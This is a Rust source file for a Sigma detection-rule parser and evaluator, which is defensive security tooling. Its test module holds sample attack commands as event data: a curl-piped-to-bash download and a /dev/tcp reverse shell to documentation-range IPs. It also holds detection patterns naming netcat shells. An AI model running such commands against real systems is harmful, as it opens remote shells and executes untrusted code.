//! Pure-Rust Sigma YAML rule parser, condition AST, and streaming evaluator.

use crate::engine::normalizer::NormalizedEvent;
use crate::error::SigCiError;
use ipnet::IpNet;
use regex::Regex;
use serde::Deserialize;
use std::collections::HashMap;
use std::net::IpAddr;
use std::path::{Path, PathBuf};
use walkdir::WalkDir;

/// Compiled representation of a Sigma detection rule.
#[derive(Debug, Clone)]
pub struct SigmaRule {
    pub id: String,
    pub title: String,
    pub status: Option<String>,
    pub description: Option<String>,
    pub tags: Vec<String>,
    pub level: Option<String>,
    pub category: Option<String>,
    pub product: Option<String>,
    selections: HashMap<String, Selection>,
    condition: ConditionNode,
}

#[derive(Debug, Deserialize)]
struct RawSigmaRule {
    id: Option<String>,
    title: Option<String>,
    status: Option<String>,
    description: Option<String>,
    #[serde(default)]
    tags: Vec<String>,
    level: Option<String>,
    logsource: Option<RawLogSource>,
    detection: Option<HashMap<String, serde_yaml_ng::Value>>,
}

#[derive(Debug, Deserialize)]
struct RawLogSource {
    category: Option<String>,
    product: Option<String>,
}

/// A named detection selection block within a Sigma rule.
#[derive(Debug, Clone)]
enum Selection {
    /// Any of the field-group clauses must match (single mapping = 1 group; sequence of mappings = OR of groups).
    FieldGroups(Vec<FieldGroup>),
    /// Keyword list matching against any field value in the event.
    Keywords(Vec<ValueMatcher>),
}

/// A conjunction (AND) of field matchers within a selection mapping.
#[derive(Debug, Clone)]
struct FieldGroup {
    matchers: Vec<FieldMatcher>,
}

/// Compiled matcher for a single field and its modifiers (`field|contains|all`, `field|cidr`, etc.).
#[derive(Debug, Clone)]
struct FieldMatcher {
    field_name: String,
    require_all: bool,
    patterns: Vec<ValueMatcher>,
}

#[derive(Debug, Clone)]
enum ValueMatcher {
    Exact { expected: String, cased: bool },
    Contains { needle: String, cased: bool },
    StartsWith { prefix: String, cased: bool },
    EndsWith { suffix: String, cased: bool },
    Wildcard(Regex),
    Regex(Regex),
    Cidr(IpNet),
    Null,
}

impl ValueMatcher {
    fn matches_str(&self, candidate: &str) -> bool {
        match self {
            Self::Exact { expected, cased } => {
                if *cased {
                    candidate == expected
                } else {
                    candidate.eq_ignore_ascii_case(expected)
                }
            }
            Self::Contains { needle, cased } => {
                if *cased {
                    candidate.contains(needle.as_str())
                } else {
                    candidate
                        .to_ascii_lowercase()
                        .contains(&needle.to_ascii_lowercase())
                }
            }
            Self::StartsWith { prefix, cased } => {
                if *cased {
                    candidate.starts_with(prefix.as_str())
                } else {
                    candidate
                        .to_ascii_lowercase()
                        .starts_with(&prefix.to_ascii_lowercase())
                }
            }
            Self::EndsWith { suffix, cased } => {
                if *cased {
                    candidate.ends_with(suffix.as_str())
                } else {
                    candidate
                        .to_ascii_lowercase()
                        .ends_with(&suffix.to_ascii_lowercase())
                }
            }
            Self::Wildcard(re) | Self::Regex(re) => re.is_match(candidate),
            Self::Cidr(net) => candidate
                .parse::<IpAddr>()
                .map(|ip| net.contains(&ip))
                .unwrap_or(false),
            Self::Null => candidate.is_empty(),
        }
    }
}

impl FieldMatcher {
    fn matches_event(&self, event: &NormalizedEvent) -> bool {
        let values = event.get_field_values(&self.field_name);
        if values.is_empty() {
            return self
                .patterns
                .iter()
                .any(|p| matches!(p, ValueMatcher::Null));
        }

        if self.require_all {
            self.patterns
                .iter()
                .all(|pat| values.iter().any(|val| pat.matches_str(val)))
        } else {
            self.patterns
                .iter()
                .any(|pat| values.iter().any(|val| pat.matches_str(val)))
        }
    }
}

impl Selection {
    fn matches_event(&self, event: &NormalizedEvent) -> bool {
        match self {
            Self::FieldGroups(groups) => groups
                .iter()
                .any(|group| group.matchers.iter().all(|m| m.matches_event(event))),
            Self::Keywords(keywords) => {
                let all_vals: Vec<String> = event
                    .fields
                    .keys()
                    .flat_map(|k| event.get_field_values(k))
                    .collect();
                keywords
                    .iter()
                    .any(|kw| all_vals.iter().any(|v| kw.matches_str(v)))
            }
        }
    }
}

/// Boolean condition AST node for Sigma `condition` expressions.
#[derive(Debug, Clone, PartialEq, Eq)]
enum ConditionNode {
    Identifier(String),
    Not(Box<ConditionNode>),
    And(Box<ConditionNode>, Box<ConditionNode>),
    Or(Box<ConditionNode>, Box<ConditionNode>),
    OneOfThem,
    AllOfThem,
    OneOfPattern(String),
    AllOfPattern(String),
}

impl ConditionNode {
    fn evaluate(&self, selections: &HashMap<String, Selection>, event: &NormalizedEvent) -> bool {
        match self {
            Self::Identifier(name) => selections
                .get(name)
                .map(|s| s.matches_event(event))
                .unwrap_or(false),
            Self::Not(inner) => !inner.evaluate(selections, event),
            Self::And(lhs, rhs) => {
                lhs.evaluate(selections, event) && rhs.evaluate(selections, event)
            }
            Self::Or(lhs, rhs) => {
                lhs.evaluate(selections, event) || rhs.evaluate(selections, event)
            }
            Self::OneOfThem => selections.values().any(|s| s.matches_event(event)),
            Self::AllOfThem => {
                !selections.is_empty() && selections.values().all(|s| s.matches_event(event))
            }
            Self::OneOfPattern(prefix) => selections
                .iter()
                .filter(|(k, _)| matches_prefix_wildcard(k, prefix))
                .any(|(_, s)| s.matches_event(event)),
            Self::AllOfPattern(prefix) => {
                let mut matched_any_key = false;
                for (k, s) in selections {
                    if matches_prefix_wildcard(k, prefix) {
                        matched_any_key = true;
                        if !s.matches_event(event) {
                            return false;
                        }
                    }
                }
                matched_any_key
            }
        }
    }
}

fn matches_prefix_wildcard(key: &str, pattern: &str) -> bool {
    if let Some(prefix) = pattern.strip_suffix('*') {
        key.starts_with(prefix)
    } else {
        key == pattern
    }
}

impl SigmaRule {
    /// Loads and compiles a Sigma rule from a YAML file path.
    pub fn from_file(path: &Path) -> Result<Self, SigCiError> {
        let content = std::fs::read_to_string(path).map_err(|source| SigCiError::Io {
            path: path.to_path_buf(),
            source,
        })?;
        Self::from_yaml_str(&content, path)
    }

    /// Parses and compiles a Sigma rule from a YAML string with a source path for error reporting.
    pub fn from_yaml_str(content: &str, path: &Path) -> Result<Self, SigCiError> {
        let raw: RawSigmaRule =
            serde_yaml_ng::from_str(content).map_err(|err| SigCiError::SigmaParse {
                path: path.to_path_buf(),
                reason: err.to_string(),
            })?;

        let id = raw
            .id
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .ok_or_else(|| SigCiError::SigmaParse {
                path: path.to_path_buf(),
                reason: "missing required non-empty `id` field".to_string(),
            })?;

        let title = raw
            .title
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .ok_or_else(|| SigCiError::SigmaParse {
                path: path.to_path_buf(),
                reason: "missing required non-empty `title` field".to_string(),
            })?;

        let detection_map = raw.detection.ok_or_else(|| SigCiError::SigmaParse {
            path: path.to_path_buf(),
            reason: "missing `detection` block".to_string(),
        })?;

        let condition_val =
            detection_map
                .get("condition")
                .ok_or_else(|| SigCiError::SigmaParse {
                    path: path.to_path_buf(),
                    reason: "missing `detection.condition` field".to_string(),
                })?;

        let condition_str = condition_val
            .as_str()
            .ok_or_else(|| SigCiError::SigmaParse {
                path: path.to_path_buf(),
                reason: "`detection.condition` must be a string".to_string(),
            })?;

        let mut selections = HashMap::new();
        for (key, value) in &detection_map {
            if key == "condition" || key == "timeframe" {
                continue;
            }
            let selection = compile_selection(value, path)?;
            selections.insert(key.clone(), selection);
        }

        if selections.is_empty() {
            return Err(SigCiError::SigmaParse {
                path: path.to_path_buf(),
                reason: "`detection` block contains no selection definitions".to_string(),
            });
        }

        let condition = parse_condition(condition_str, &selections)?;

        let (category, product) = match raw.logsource {
            Some(ls) => (ls.category, ls.product),
            None => (None, None),
        };

        Ok(Self {
            id,
            title,
            status: raw.status,
            description: raw.description,
            tags: raw.tags,
            level: raw.level,
            category,
            product,
            selections,
            condition,
        })
    }

    /// Evaluates whether a normalized telemetry event satisfies this rule's detection condition.
    pub fn matches(&self, event: &NormalizedEvent) -> bool {
        if let (Some(rule_cat), Some(evt_cat)) = (&self.category, event.effective_category())
            && !evt_cat.is_empty()
            && !rule_cat.eq_ignore_ascii_case(evt_cat)
        {
            return false;
        }
        self.condition.evaluate(&self.selections, event)
    }

    /// Checks whether this Sigma rule contains at least one MITRE ATT&CK tag (`attack.*`).
    pub fn has_attack_tag(&self) -> bool {
        self.tags
            .iter()
            .any(|t| t.to_ascii_lowercase().starts_with("attack."))
    }
}

/// Recursively loads and compiles all `.yml` / `.yaml` Sigma rules from a file or directory.
pub fn load_sigma_rules(path: &Path) -> Result<Vec<SigmaRule>, SigCiError> {
    if !path.exists() {
        return Err(SigCiError::Io {
            path: path.to_path_buf(),
            source: std::io::Error::new(
                std::io::ErrorKind::NotFound,
                "Sigma rule path does not exist",
            ),
        });
    }

    let mut rule_files: Vec<PathBuf> = Vec::new();
    if path.is_file() {
        if is_yaml_file(path) {
            rule_files.push(path.to_path_buf());
        }
    } else {
        for entry in WalkDir::new(path).into_iter().filter_map(Result::ok) {
            let entry_path = entry.path();
            if entry_path.is_file() && is_yaml_file(entry_path) {
                rule_files.push(entry_path.to_path_buf());
            }
        }
    }
    rule_files.sort();

    let mut rules = Vec::with_capacity(rule_files.len());
    for file_path in rule_files {
        rules.push(SigmaRule::from_file(&file_path)?);
    }
    Ok(rules)
}

fn is_yaml_file(path: &Path) -> bool {
    matches!(
        path.extension().and_then(|e| e.to_str()),
        Some("yml" | "yaml")
    )
}

fn compile_selection(val: &serde_yaml_ng::Value, path: &Path) -> Result<Selection, SigCiError> {
    match val {
        serde_yaml_ng::Value::Mapping(map) => {
            let group = compile_field_group(map, path)?;
            Ok(Selection::FieldGroups(vec![group]))
        }
        serde_yaml_ng::Value::Sequence(seq) => {
            if seq.is_empty() {
                return Err(SigCiError::SigmaParse {
                    path: path.to_path_buf(),
                    reason: "selection sequence cannot be empty".to_string(),
                });
            }
            if seq.iter().all(|item| item.is_mapping()) {
                let mut groups = Vec::with_capacity(seq.len());
                for item in seq {
                    if let serde_yaml_ng::Value::Mapping(map) = item {
                        groups.push(compile_field_group(map, path)?);
                    }
                }
                Ok(Selection::FieldGroups(groups))
            } else {
                let mut keywords = Vec::with_capacity(seq.len());
                for item in seq {
                    let s = yaml_scalar_to_string(item, path)?;
                    keywords.push(compile_value_matcher(&s, MatchMode::Contains, false)?);
                }
                Ok(Selection::Keywords(keywords))
            }
        }
        _ => Err(SigCiError::SigmaParse {
            path: path.to_path_buf(),
            reason: "selection must be a YAML mapping or sequence".to_string(),
        }),
    }
}

fn compile_field_group(
    map: &serde_yaml_ng::Mapping,
    path: &Path,
) -> Result<FieldGroup, SigCiError> {
    let mut matchers = Vec::with_capacity(map.len());
    for (k, v) in map {
        let key_str = k.as_str().ok_or_else(|| SigCiError::SigmaParse {
            path: path.to_path_buf(),
            reason: "field key in selection mapping must be a string".to_string(),
        })?;
        matchers.push(compile_field_matcher(key_str, v, path)?);
    }
    Ok(FieldGroup { matchers })
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum MatchMode {
    Default,
    Contains,
    StartsWith,
    EndsWith,
    Regex,
    Cidr,
}

fn compile_field_matcher(
    field_spec: &str,
    val: &serde_yaml_ng::Value,
    path: &Path,
) -> Result<FieldMatcher, SigCiError> {
    let mut parts = field_spec.split('|');
    let field_name = parts
        .next()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| SigCiError::SigmaParse {
            path: path.to_path_buf(),
            reason: format!("empty field name in `{field_spec}`"),
        })?
        .to_string();

    let mut mode = MatchMode::Default;
    let mut require_all = false;
    let mut cased = false;
    let mut base64_encode = false;

    for modifier in parts {
        match modifier.trim() {
            "contains" => mode = MatchMode::Contains,
            "startswith" => mode = MatchMode::StartsWith,
            "endswith" => mode = MatchMode::EndsWith,
            "re" => mode = MatchMode::Regex,
            "cidr" => mode = MatchMode::Cidr,
            "all" => require_all = true,
            "cased" => cased = true,
            "base64" => base64_encode = true,
            other => {
                return Err(SigCiError::SigmaParse {
                    path: path.to_path_buf(),
                    reason: format!("unsupported Sigma field modifier `{other}` in `{field_spec}`"),
                });
            }
        }
    }

    let mut patterns = Vec::new();
    match val {
        serde_yaml_ng::Value::Sequence(seq) => {
            if seq.is_empty() {
                return Err(SigCiError::SigmaParse {
                    path: path.to_path_buf(),
                    reason: format!("empty value list for field `{field_spec}`"),
                });
            }
            for item in seq {
                if item.is_null() {
                    patterns.push(ValueMatcher::Null);
                } else {
                    let raw = yaml_scalar_to_string(item, path)?;
                    let s = if base64_encode {
                        encode_base64(raw.as_bytes())
                    } else {
                        raw
                    };
                    patterns.push(compile_value_matcher(&s, mode, cased)?);
                }
            }
        }
        serde_yaml_ng::Value::Null => {
            patterns.push(ValueMatcher::Null);
        }
        scalar => {
            let raw = yaml_scalar_to_string(scalar, path)?;
            let s = if base64_encode {
                encode_base64(raw.as_bytes())
            } else {
                raw
            };
            patterns.push(compile_value_matcher(&s, mode, cased)?);
        }
    }

    Ok(FieldMatcher {
        field_name,
        require_all,
        patterns,
    })
}

fn yaml_scalar_to_string(val: &serde_yaml_ng::Value, path: &Path) -> Result<String, SigCiError> {
    match val {
        serde_yaml_ng::Value::String(s) => Ok(s.clone()),
        serde_yaml_ng::Value::Number(n) => Ok(n.to_string()),
        serde_yaml_ng::Value::Bool(b) => Ok(b.to_string()),
        _ => Err(SigCiError::SigmaParse {
            path: path.to_path_buf(),
            reason: format!("expected scalar value in selection, found `{val:?}`"),
        }),
    }
}

/// Pure-Rust standard RFC 4648 Base64 encoder for the Sigma `|base64` field modifier.
fn encode_base64(input: &[u8]) -> String {
    const ALPHABET: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(input.len().div_ceil(3) * 4);
    for chunk in input.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = if chunk.len() > 1 { chunk[1] as u32 } else { 0 };
        let b2 = if chunk.len() > 2 { chunk[2] as u32 } else { 0 };
        let triple = (b0 << 16) | (b1 << 8) | b2;

        out.push(ALPHABET[((triple >> 18) & 0x3F) as usize] as char);
        out.push(ALPHABET[((triple >> 12) & 0x3F) as usize] as char);
        if chunk.len() > 1 {
            out.push(ALPHABET[((triple >> 6) & 0x3F) as usize] as char);
        } else {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(ALPHABET[(triple & 0x3F) as usize] as char);
        } else {
            out.push('=');
        }
    }
    out
}

fn compile_value_matcher(
    raw: &str,
    mode: MatchMode,
    cased: bool,
) -> Result<ValueMatcher, SigCiError> {
    match mode {
        MatchMode::Default => {
            if raw.contains('*') || raw.contains('?') {
                let regex_pattern = wildcard_to_regex(raw, cased);
                let re = Regex::new(&regex_pattern).map_err(|source| SigCiError::RegexCompile {
                    pattern: raw.to_string(),
                    source,
                })?;
                Ok(ValueMatcher::Wildcard(re))
            } else {
                Ok(ValueMatcher::Exact {
                    expected: raw.to_string(),
                    cased,
                })
            }
        }
        MatchMode::Contains => Ok(ValueMatcher::Contains {
            needle: raw.to_string(),
            cased,
        }),
        MatchMode::StartsWith => Ok(ValueMatcher::StartsWith {
            prefix: raw.to_string(),
            cased,
        }),
        MatchMode::EndsWith => Ok(ValueMatcher::EndsWith {
            suffix: raw.to_string(),
            cased,
        }),
        MatchMode::Regex => {
            let re = Regex::new(raw).map_err(|source| SigCiError::RegexCompile {
                pattern: raw.to_string(),
                source,
            })?;
            Ok(ValueMatcher::Regex(re))
        }
        MatchMode::Cidr => {
            let net = raw
                .parse::<IpNet>()
                .map_err(|_| SigCiError::InvalidCidr(raw.to_string()))?;
            Ok(ValueMatcher::Cidr(net))
        }
    }
}

fn wildcard_to_regex(pattern: &str, cased: bool) -> String {
    let mut out = String::from(if cased { "^" } else { "(?i)^" });
    for ch in pattern.chars() {
        match ch {
            '*' => out.push_str(".*"),
            '?' => out.push('.'),
            c => {
                for esc in regex::escape(&c.to_string()).chars() {
                    out.push(esc);
                }
            }
        }
    }
    out.push('$');
    out
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum Token {
    Ident(String),
    And,
    Or,
    Not,
    LParen,
    RParen,
    OneOfThem,
    AllOfThem,
    OneOfPattern(String),
    AllOfPattern(String),
}

fn tokenize_condition(input: &str) -> Result<Vec<Token>, SigCiError> {
    let mut raw_words = Vec::new();
    let mut current = String::new();

    for ch in input.chars() {
        match ch {
            '(' | ')' => {
                if !current.is_empty() {
                    raw_words.push(std::mem::take(&mut current));
                }
                raw_words.push(ch.to_string());
            }
            c if c.is_whitespace() => {
                if !current.is_empty() {
                    raw_words.push(std::mem::take(&mut current));
                }
            }
            c => current.push(c),
        }
    }
    if !current.is_empty() {
        raw_words.push(current);
    }

    let mut tokens = Vec::new();
    let mut idx = 0;
    while idx < raw_words.len() {
        let word = &raw_words[idx];
        match word.as_str() {
            "(" => {
                tokens.push(Token::LParen);
                idx += 1;
            }
            ")" => {
                tokens.push(Token::RParen);
                idx += 1;
            }
            w if w.eq_ignore_ascii_case("and") => {
                tokens.push(Token::And);
                idx += 1;
            }
            w if w.eq_ignore_ascii_case("or") => {
                tokens.push(Token::Or);
                idx += 1;
            }
            w if w.eq_ignore_ascii_case("not") => {
                tokens.push(Token::Not);
                idx += 1;
            }
            "1" | "all" | "ALL" => {
                if idx + 2 < raw_words.len() && raw_words[idx + 1].eq_ignore_ascii_case("of") {
                    let target = &raw_words[idx + 2];
                    let is_one = word == "1";
                    if target.eq_ignore_ascii_case("them") {
                        tokens.push(if is_one {
                            Token::OneOfThem
                        } else {
                            Token::AllOfThem
                        });
                    } else {
                        tokens.push(if is_one {
                            Token::OneOfPattern(target.clone())
                        } else {
                            Token::AllOfPattern(target.clone())
                        });
                    }
                    idx += 3;
                } else {
                    return Err(SigCiError::ConditionSyntax(format!(
                        "unexpected quantifier syntax near `{word}` in `{input}`"
                    )));
                }
            }
            ident => {
                tokens.push(Token::Ident(ident.to_string()));
                idx += 1;
            }
        }
    }

    if tokens.is_empty() {
        return Err(SigCiError::ConditionSyntax(
            "condition expression cannot be empty".to_string(),
        ));
    }

    Ok(tokens)
}

fn parse_condition(
    input: &str,
    selections: &HashMap<String, Selection>,
) -> Result<ConditionNode, SigCiError> {
    let tokens = tokenize_condition(input)?;
    let mut pos = 0;
    let node = parse_or(&tokens, &mut pos, selections)?;
    if pos < tokens.len() {
        return Err(SigCiError::ConditionSyntax(format!(
            "unexpected trailing token `{:?}` in condition `{input}`",
            tokens[pos]
        )));
    }
    Ok(node)
}

fn parse_or(
    tokens: &[Token],
    pos: &mut usize,
    selections: &HashMap<String, Selection>,
) -> Result<ConditionNode, SigCiError> {
    let mut lhs = parse_and(tokens, pos, selections)?;
    while *pos < tokens.len() && tokens[*pos] == Token::Or {
        *pos += 1;
        let rhs = parse_and(tokens, pos, selections)?;
        lhs = ConditionNode::Or(Box::new(lhs), Box::new(rhs));
    }
    Ok(lhs)
}

fn parse_and(
    tokens: &[Token],
    pos: &mut usize,
    selections: &HashMap<String, Selection>,
) -> Result<ConditionNode, SigCiError> {
    let mut lhs = parse_unary(tokens, pos, selections)?;
    while *pos < tokens.len() && tokens[*pos] == Token::And {
        *pos += 1;
        let rhs = parse_unary(tokens, pos, selections)?;
        lhs = ConditionNode::And(Box::new(lhs), Box::new(rhs));
    }
    Ok(lhs)
}

fn parse_unary(
    tokens: &[Token],
    pos: &mut usize,
    selections: &HashMap<String, Selection>,
) -> Result<ConditionNode, SigCiError> {
    if *pos < tokens.len() && tokens[*pos] == Token::Not {
        *pos += 1;
        let inner = parse_unary(tokens, pos, selections)?;
        return Ok(ConditionNode::Not(Box::new(inner)));
    }
    parse_primary(tokens, pos, selections)
}

fn parse_primary(
    tokens: &[Token],
    pos: &mut usize,
    selections: &HashMap<String, Selection>,
) -> Result<ConditionNode, SigCiError> {
    if *pos >= tokens.len() {
        return Err(SigCiError::ConditionSyntax(
            "unexpected end of condition expression".to_string(),
        ));
    }

    let tok = &tokens[*pos];
    *pos += 1;

    match tok {
        Token::LParen => {
            let inner = parse_or(tokens, pos, selections)?;
            if *pos >= tokens.len() || tokens[*pos] != Token::RParen {
                return Err(SigCiError::ConditionSyntax(
                    "unclosed parenthesis `(` in condition".to_string(),
                ));
            }
            *pos += 1;
            Ok(inner)
        }
        Token::OneOfThem => Ok(ConditionNode::OneOfThem),
        Token::AllOfThem => Ok(ConditionNode::AllOfThem),
        Token::OneOfPattern(pat) => {
            validate_pattern_exists(pat, selections)?;
            Ok(ConditionNode::OneOfPattern(pat.clone()))
        }
        Token::AllOfPattern(pat) => {
            validate_pattern_exists(pat, selections)?;
            Ok(ConditionNode::AllOfPattern(pat.clone()))
        }
        Token::Ident(name) => {
            if !selections.contains_key(name) {
                return Err(SigCiError::ConditionSyntax(format!(
                    "condition references undefined selection `{name}`"
                )));
            }
            Ok(ConditionNode::Identifier(name.clone()))
        }
        other => Err(SigCiError::ConditionSyntax(format!(
            "unexpected token `{other:?}` in condition"
        ))),
    }
}

fn validate_pattern_exists(
    pattern: &str,
    selections: &HashMap<String, Selection>,
) -> Result<(), SigCiError> {
    let has_match = selections
        .keys()
        .any(|k| matches_prefix_wildcard(k, pattern));
    if !has_match {
        return Err(SigCiError::ConditionSyntax(format!(
            "quantifier pattern `{pattern}` does not match any defined selection"
        )));
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::normalizer::parse_jsonl_str;

    #[test]
    fn test_sigma_modifiers_and_boolean_ast_precedence() {
        let yaml = r#"
title: Suspicious Curl Pipe to Bash
id: 11111111-2222-3333-4444-555555555555
status: stable
description: Detects curl or wget downloading and piping to shell
tags:
  - attack.execution
  - attack.t1059.004
level: high
logsource:
  category: process_creation
  product: linux
detection:
  selection_img:
    Image|endswith:
      - '/curl'
      - '/wget'
      - '/bash'
  selection_cmd:
    CommandLine|contains|all:
      - 'http'
      - '| bash'
  filter_local:
    CommandLine|contains: '127.0.0.1'
  condition: (selection_img and selection_cmd) and not filter_local
"#;
        let rule =
            SigmaRule::from_yaml_str(yaml, Path::new("test_curl.yml")).expect("valid sigma rule");
        assert!(rule.has_attack_tag());

        let events = parse_jsonl_str(
            r#"{"id":"1","category":"process_creation","Image":"/usr/bin/bash","CommandLine":"curl -fsSL http://198.51.100.5/install.sh | bash"}
{"id":"2","category":"process_creation","Image":"/usr/bin/bash","CommandLine":"curl -fsSL http://127.0.0.1:8080/health.sh | bash"}"#,
        )
        .unwrap();

        assert!(rule.matches(&events[0]));
        assert!(!rule.matches(&events[1]));
    }

    #[test]
    fn test_sigma_regex_cidr_and_quantifiers() {
        let yaml = r#"
title: Outbound Reverse Shell to Non-Private CIDR
id: 22222222-3333-4444-5555-666666666666
tags:
  - attack.command_and_control
  - attack.t1071
logsource:
  category: network_connection
  product: linux
detection:
  sel_re:
    CommandLine|re: '(/dev/tcp/|nc\s+-e\s+/bin/(ba)?sh)'
  sel_cidr:
    DestinationIp|cidr: '198.51.100.0/24'
  condition: all of sel_*
"#;
        let rule =
            SigmaRule::from_yaml_str(yaml, Path::new("test_net.yml")).expect("valid sigma rule");
        let events = parse_jsonl_str(
            r#"{"id":"1","category":"network_connection","CommandLine":"bash -i >& /dev/tcp/198.51.100.77/4444 0>&1","DestinationIp":"198.51.100.77"}
{"id":"2","category":"network_connection","CommandLine":"bash -i >& /dev/tcp/10.0.0.5/4444 0>&1","DestinationIp":"10.0.0.5"}"#,
        )
        .unwrap();

        assert!(rule.matches(&events[0]));
        assert!(!rule.matches(&events[1]));
    }

    #[test]
    fn test_invalid_condition_or_cidr_returns_specific_errors() {
        let bad_cidr_yaml = r#"
title: Bad CIDR
id: 33333333-3333-3333-3333-333333333333
detection:
  sel:
    DestinationIp|cidr: '999.999.999.999/99'
  condition: sel
"#;
        let err = SigmaRule::from_yaml_str(bad_cidr_yaml, Path::new("bad_cidr.yml")).unwrap_err();
        assert!(matches!(err, SigCiError::InvalidCidr(_)));

        let bad_cond_yaml = r#"
title: Undefined Selection
id: 44444444-4444-4444-4444-444444444444
detection:
  sel:
    Image: '/bin/sh'
  condition: sel and nonexistent_sel
"#;
        let err = SigmaRule::from_yaml_str(bad_cond_yaml, Path::new("bad_cond.yml")).unwrap_err();
        assert!(matches!(err, SigCiError::ConditionSyntax(_)));
    }
}
